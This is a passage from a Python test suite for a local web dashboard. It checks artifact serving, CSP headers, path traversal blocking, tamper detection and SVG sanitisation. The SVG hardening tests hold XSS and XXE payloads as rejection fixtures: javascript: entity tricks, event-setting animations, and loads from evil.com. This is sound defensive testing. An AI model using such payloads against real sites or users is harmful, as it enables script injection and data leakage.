                "t12.visual.symlink_escape",
            )

        # 3b. Spin up real ThreadingHTTPServer on 127.0.0.1:0 (interactive=True to verify POST /api/artifact is STILL 405)
        srv = mod_webui.create_server(proj, host="127.0.0.1", port=0, interactive=True)
        port = srv.server_address[1]
        base = f"http://127.0.0.1:{port}"
        th = threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        th.start()
        try:
            st_code, _st_h, st_body = _http_get_raw(f"{base}/api/state")
            st_obj = json.loads(st_body.decode("utf-8"))
            cp = st_obj.get("cache_pacing") or {}
            s.check(
                st_code == 200
                and cp.get("total_turns") == 1
                and abs(cp.get("overall_cache_hit_ratio", 0.0) - 0.95) < 1e-4
                and cp.get("total_saved_usd", 0.0) > 0.0,
                "GET /api/state surfaces live cache_pacing metrics (95.0% hit ratio + saved USD)",
                "t12.ui.state_cache_pacing",
            )

            # Valid registered PNG + nested clean SVG with exact sandboxed CSP headers
            c_png, h_png, b_png = _http_get_raw(f"{base}/api/artifact/r1-before/before.png")
            c_svg, h_svg, b_svg = _http_get_raw(f"{base}/api/artifact/r2-after/plots/clean.svg")
            s.check(
                c_png == 200
                and b_png == png_before
                and h_png.get("content-type") == "image/png"
                and h_png.get("content-security-policy") == "default-src 'none'; sandbox"
                and h_png.get("x-content-type-options") == "nosniff"
                and h_png.get("x-frame-options") == "DENY"
                and c_svg == 200
                and b_svg == clean_svg
                and h_svg.get("content-type") == "image/svg+xml"
                and h_svg.get("content-security-policy") == "default-src 'none'; sandbox",
                "GET /api/artifact serves allowlisted PNG & nested SVG with exact CSP `default-src 'none'; sandbox` + nosniff",
                "t12.ui.artifact_serve_sandboxed",
            )

            # Security rejections: unregistered file (404), traversal (400), encoded traversal (400), POST (405)
            c_unreg, _, b_unreg = _http_get_raw(f"{base}/api/artifact/r1-before/unregistered.txt")
            c_trav1, _, _ = _http_get_raw(f"{base}/api/artifact/r1-before/..%2F..%2F.env")
            c_trav2, _, _ = _http_get_raw(f"{base}/api/artifact/r1-before/../.env")
            c_trav3, _, _ = _http_get_raw(f"{base}/api/artifact/..%2Fruns/r1-before/before.png")
            c_post, _ = _http_post_raw(f"{base}/api/artifact/r1-before/before.png")
            s.check(
                c_unreg == 404
                and b"SHOULD_NOT_BE_SERVED" not in b_unreg
                and c_trav1 == 400
                and c_trav2 == 400
                and c_trav3 == 400
                and c_post == 405,
                f"Artifact security blocks unregistered (404={c_unreg}), traversal (400={c_trav1},{c_trav2},{c_trav3}), and POST (405={c_post})",
                "t12.ui.artifact_security",
            )

            # On-disk tamper detection: mutate after.png after registration -> 403 SHA-256 mismatch
            (r2 / "after.png").write_bytes(_make_minimal_png((0, 0, 0)))
            c_tamp, _, b_tamp = _http_get_raw(f"{base}/api/artifact/r2-after/after.png")
            (r2 / "after.png").write_bytes(png_after)
            c_restored, _, b_restored = _http_get_raw(f"{base}/api/artifact/r2-after/after.png")
            s.check(
                c_tamp == 403
                and b"SHA-256" in b_tamp
                and c_restored == 200
                and b_restored == png_after,
                "GET /api/artifact detects on-disk tampering via SHA-256 mismatch (403) and succeeds when restored (200)",
                "t12.ui.artifact_sha256_tamper",
            )

            # Dashboard HTML includes visual compare panel + cache pacing card + zero external CDN URLs
            c_html, _, b_html = _http_get_raw(f"{base}/")
            doc = b_html.decode("utf-8")
            ext_urls = [
                u for u in re.findall(r"https?://[^\s'\"<>]+", doc)
                if not u.startswith("http://www.w3.org/2000/svg")
            ]
            s.check(
                c_html == 200
                and 'id="visual-compare-panel"' in doc
                and 'id="vis-before"' in doc
                and 'id="vis-after"' in doc
                and 'id="card-cache-pacing"' in doc
                and 'id="kpi-cache-hit"' in doc
                and len(ext_urls) == 0,
                "GET / renders Before/After visual compare panel + Cache Pacing card with zero external CDN URLs",
                "t12.ui.dashboard_panels_airgapped",
            )
        finally:
            srv.shutdown()
            srv.server_close()
            th.join(timeout=5.0)

        # 3c. Static offline HTML export embeds validated base64 data URIs and stays 100% air-gapped
        out_html = proj / "exports" / "v5-report.html"
        exp = mod_webui.export_static_html(proj, out_html)
        exported_doc = out_html.read_text(encoding="utf-8")
        expected_b64 = base64.b64encode(png_before).decode("ascii")
        exp_ext_urls = [
            u for u in re.findall(r"https?://[^\s'\"<>]+", exported_doc)
            if not u.startswith("http://www.w3.org/2000/svg")
        ]
        s.check(
            exp["ok"]
            and exp.get("embedded_artifacts", 0) >= 4
            and f"data:image/png;base64,{expected_b64}" in exported_doc
            and "SHOULD_NOT_BE_SERVED" not in exported_doc
            and "DO_NOT_SERVE" not in exported_doc
            and len(exp_ext_urls) == 0,
            f"export_static_html embeds {exp.get('embedded_artifacts')} verified base64 artifacts with zero leaks and zero CDN URLs",
            "t12.ui.static_export_artifacts",
        )

        # 3d. End-to-end score_run() auto-registering visual_artifacts emitted by frozen evaluator JSON (filtering malicious SVG)
        (proj / "eval").mkdir(parents=True, exist_ok=True)
        (proj / "eval" / "eval_vis.py").write_text(
            "import json, sys\n"
            "print(json.dumps({'val/psnr': 33.1, 'visual_artifacts': ['eval_out.png', 'bad.svg']}))\n",
            encoding="utf-8",
        )
        r3 = proj / "runs" / "r3-eval"
        r3.mkdir(parents=True, exist_ok=True)
        (r3 / "manifest.json").write_text(json.dumps({"run_id": "r3-eval", "name": "r3-eval"}), encoding="utf-8")
        (r3 / "eval_out.png").write_bytes(png_after)
        (r3 / "bad.svg").write_text("<svg><script>alert(1)</script></svg>", encoding="utf-8")
        sc_res = mod_score.score_run(
            proj,
            cfg,
            r3,
            eval_cmd=[sys.executable, str(proj / "eval" / "eval_vis.py"), "{run_dir}"],
        )
        sc_disk = json.loads((r3 / "score.json").read_text(encoding="utf-8"))
        s.check(
            sc_res["ok"]
            and abs(sc_res["value"] - 33.1) < 1e-6
            and len(sc_disk.get("visual_artifacts") or []) == 1
            and sc_disk["visual_artifacts"][0]["filename"] == "eval_out.png"
            and sc_disk["visual_artifacts"][0]["sha256"] == hashlib.sha256(png_after).hexdigest(),
            "score_run() auto-registers valid evaluator visual_artifacts into score.json while filtering malicious SVGs",
            "t12.visual.score_run_e2e",
        )

        # 3e. C2 Regression: close ALL 5 v3-verifier SVG XSS/XXE/external-URI bypasses + bonus vectors while preserving clean geometric SVGs
        c2_bypasses = {
            "c2_entity_js.svg": '<svg xmlns="http://www.w3.org/2000/svg"><a href="&#106;avascript:alert(1)"><rect width="10" height="10"/></a></svg>',
            "c2_animate_hex.svg": '<svg xmlns="http://www.w3.org/2000/svg"><a href="#"><animate attributeName="href" values="&#x6a;avascript:alert(1)"/></a></svg>',
            "c2_use_data_svg.svg": '<svg xmlns="http://www.w3.org/2000/svg"><use href="data:image/svg+xml;base64,PHN2Zy8+#x"/></svg>',
            "c2_style_import.svg": '<svg xmlns="http://www.w3.org/2000/svg"><style>@import url("https://evil.com/leak");</style></svg>',
            "c2_doctype_dtd.svg": '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "https://evil.com/x.dtd"><svg xmlns="http://www.w3.org/2000/svg"/>',
            "c2_double_entity.svg": '<svg xmlns="http://www.w3.org/2000/svg"><rect values="&amp;#106;avascript:alert(1)"/></svg>',
            "c2_ctrl_js.svg": '<svg xmlns="http://www.w3.org/2000/svg"><rect href="java&#9;script:alert(1)"/></svg>',
            "c2_set_elem.svg": '<svg xmlns="http://www.w3.org/2000/svg"><set attributeName="onbegin" to="alert(1)"/></svg>',
            "c2_image_ext.svg": '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.com/px.png"/></svg>',
            "c2_xml_stylesheet.svg": '<?xml-stylesheet href="https://evil.com/x.xsl"?><svg xmlns="http://www.w3.org/2000/svg"/>',
            "c2_inline_style_url.svg": '<svg xmlns="http://www.w3.org/2000/svg"><rect style="background:url(https://evil.com/leak)"/></svg>',
            "c2_dotted_ns_script.svg": '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x.y="http://www.w3.org/2000/svg"><x.y:script>alert(1)</x.y:script></svg>',
            "c2_malformed_xml.svg": '<svg xmlns="http://www.w3.org/2000/svg"><rect',
        }
        rejected_all = True
        for fname, content in c2_bypasses.items():
            (r3 / fname).write_text(content, encoding="utf-8")
            rp, rec, err = mod_score.validate_visual_artifact(r3, proj, fname, cfg=cfg)
            if rp is not None or rec is not None or not err:
                rejected_all = False

        legit_svgs = {
            "page_preview.svg": (
                '<svg xmlns="http://www.w3.org/2000/svg" width="360" height="120" viewBox="0 0 360 120">'
                '<rect width="360" height="120" rx="8" fill="#0f172a"/>'
                '<text x="20" y="34" fill="#f8fafc" font-family="sans-serif" font-size="14">Landing Page</text>'
                '<text x="20" y="58" fill="#94a3b8" font-family="sans-serif" font-size="12">'
                'score=0.750 | checks=6/8 | bytes=1024</text>'
                '<rect x="20" y="76" width="210" height="14" rx="4" fill="#22c55e"/>'
                '</svg>\n'
            ),
            "geom_grad.svg": (
                '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="80">'
                '<defs><linearGradient id="g"><stop offset="0%" stop-color="#38bdf8"/>'
                '<stop offset="100%" stop-color="#22c55e"/></linearGradient></defs>'
                '<rect width="120" height="80" fill="url(#g)"/>'
                '<circle cx="40" cy="40" r="12" fill="#fff"/>'
                '<line x1="0" y1="0" x2="120" y2="80" stroke="#000"/>'
                '<path d="M10 10 L50 50 Z" stroke="#000"/>'
                '<text x="5" y="75">x &lt; a</text>'
                '</svg>'
            ),
        }
        accepted_legit = True
        for fname, content in legit_svgs.items():
            (r3 / fname).write_text(content, encoding="utf-8")
            rp, rec, err = mod_score.validate_visual_artifact(r3, proj, fname, cfg=cfg)
            if rp is None or rec is None or err is not None or rec.get("mime") != "image/svg+xml":
                accepted_legit = False

        s.check(
            rejected_all and accepted_legit,
            f"C2: rejected all {len(c2_bypasses)} SVG XSS/XXE/entity/dotted-NS/malformed-XML bypasses while passing {len(legit_svgs)} clean geometric SVGs",
            "t12.visual.c2_svg_hardening",
        )

        # 3f. v6.0.0: _common.match_glob prefix preservation, static assets, SSE runs_rev/lineage_rev, multi-campaign, SSE 503 cap & non-loopback warning
        s.check(
            mod_common.match_glob("a/x/y/b.py", "a/**/b.py")
            and mod_common.match_glob("a/b.py", "a/**/b.py")
            and not mod_common.match_glob("z/b.py", "a/**/b.py")
            and not mod_common.match_glob("other/a/b.py", "a/**/b.py")
            and mod_common.match_glob("data/test/labels.csv", "data/test")
            and mod_common.strip_rel_prefix("/etc/passwd") == "/etc/passwd"
            and mod_common.strip_rel_prefix("./.env") == ".env",
            "_common.match_glob preserves prefix before **/ and _common.strip_rel_prefix preserves leading / and .",
            "t12.v6.common_glob_and_strip",
        )

        # Static assets extracted cleanly & inlined with UX controls and theme CSS vars (zero hardcoded #e6edf3 in SVG JS)
        static_dir = Path(mod_webui.__file__).resolve().parent / "static"
        app_js_txt = (static_dir / "app.js").read_text(encoding="utf-8")
        app_css_txt = (static_dir / "app.css").read_text(encoding="utf-8")
        rendered_v6 = mod_webui.render_dashboard_html(proj, static_snapshot=None, interactive=False)
        s.check(
            (static_dir / "index.html").is_file()
            and (static_dir / "app.css").is_file()
            and (static_dir / "app.js").is_file()
            and "#e6edf3" not in app_js_txt
            and "minmax(min(100%, 420px), 1fr)" in app_css_txt
            and 'id="lineage-campaign-select"' in rendered_v6
            and 'id="runs-search"' in rendered_v6
            and 'id="curve-log-toggle"' in rendered_v6
            and 'id="curve-mode-toggle"' in rendered_v6
            and 'id="ctrl-campaign-select"' in rendered_v6
            and "runs_rev" in app_js_txt
            and "lineage_rev" in app_js_txt,
            "WebUI loads static/{index.html,app.css,app.js} with theme-safe SVG vars, mobile grid, multi-campaign select, search/pagination, log-Y & Pareto view",
            "t12.v6.ui_static_assets_and_ux",
        )

        # SSE runs_rev / lineage_rev change detection + multi-campaign lineage + SSE concurrency cap + non-loopback stderr warning
        (proj / "experiments" / "loop" / "camp-alpha").mkdir(parents=True, exist_ok=True)
        (proj / "experiments" / "loop" / "camp-alpha" / "state.json").write_text(json.dumps({"status": "running", "topology": "linear"}), encoding="utf-8")
        (proj / "experiments" / "loop" / "camp-beta").mkdir(parents=True, exist_ok=True)
        (proj / "experiments" / "loop" / "camp-beta" / "state.json").write_text(json.dumps({"status": "stopped", "topology": "ada-evolve"}), encoding="utf-8")
        st_a = mod_webui.collect_dashboard_state(proj)
        lin_multi = mod_webui.collect_lineage_payload(proj)
        r4 = proj / "runs" / "r4-new"
        r4.mkdir(parents=True, exist_ok=True)
        (r4 / "manifest.json").write_text(json.dumps({"run_id": "r4-new", "name": "new"}), encoding="utf-8")
        st_b = mod_webui.collect_dashboard_state(proj)
        (proj / "experiments" / "loop" / "camp-beta" / "DEAD_ENDS.md").write_text("- avoid lr=99\n", encoding="utf-8")
        st_c = mod_webui.collect_dashboard_state(proj)

        # SSE concurrency cap (max_sse_clients=1): occupy slot -> 503 Retry-After: 5
        srv_cap = mod_webui.create_server(proj, host="127.0.0.1", port=0, max_sse_clients=1)
        th_cap = threading.Thread(target=srv_cap.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True)
        th_cap.start()
        try:
            assert srv_cap.acquire_sse_slot() is True
            c_503, h_503, _ = _http_get_raw(f"http://127.0.0.1:{srv_cap.server_address[1]}/api/events?once=1")
            srv_cap.release_sse_slot()
            c_200, _, b_sse = _http_get_raw(f"http://127.0.0.1:{srv_cap.server_address[1]}/api/events?once=1")
        finally:
            srv_cap.shutdown()
            srv_cap.server_close()
            th_cap.join(timeout=5.0)

        # Non-loopback --interactive warning on stderr
        orig_err = sys.stderr
        buf_err = io.StringIO()
        sys.stderr = buf_err
        srv_warn = None
        try:
            srv_warn = mod_webui.create_server(proj, host="0.0.0.0", port=0, interactive=True)
        finally:
            sys.stderr = orig_err
            if srv_warn is not None:
                srv_warn.server_close()

        s.check(
            bool(st_a.get("runs_rev"))
            and bool(st_a.get("lineage_rev"))
            and st_b["runs_rev"] != st_a["runs_rev"]
            and st_c["lineage_rev"] != st_b["lineage_rev"]
            and len(lin_multi["campaigns"]) >= 2
            and c_503 == 503
            and h_503.get("retry-after") == "5"
            and c_200 == 200
            and b"runs_rev" in b_sse
            and "WARNING" in buf_err.getvalue()
            and "non-loopback" in buf_err.getvalue(),
            "WebUI emits dynamic runs_rev/lineage_rev, serves multi-campaign lineage, enforces SSE 503 cap, and warns on non-loopback --interactive",
            "t12.v6.ui_sse_rev_cap_and_warn",
        )


def main() -> int:
    s = kitlib.Suite("tier12_v5_cache_traces_ui")
    test_cache_pacing_and_alerts(s)
    test_traces_and_mcp_v5(s)
    test_visual_artifacts_and_webui(s)
    return s.summary()


if __name__ == "__main__":
    sys.exit(main())
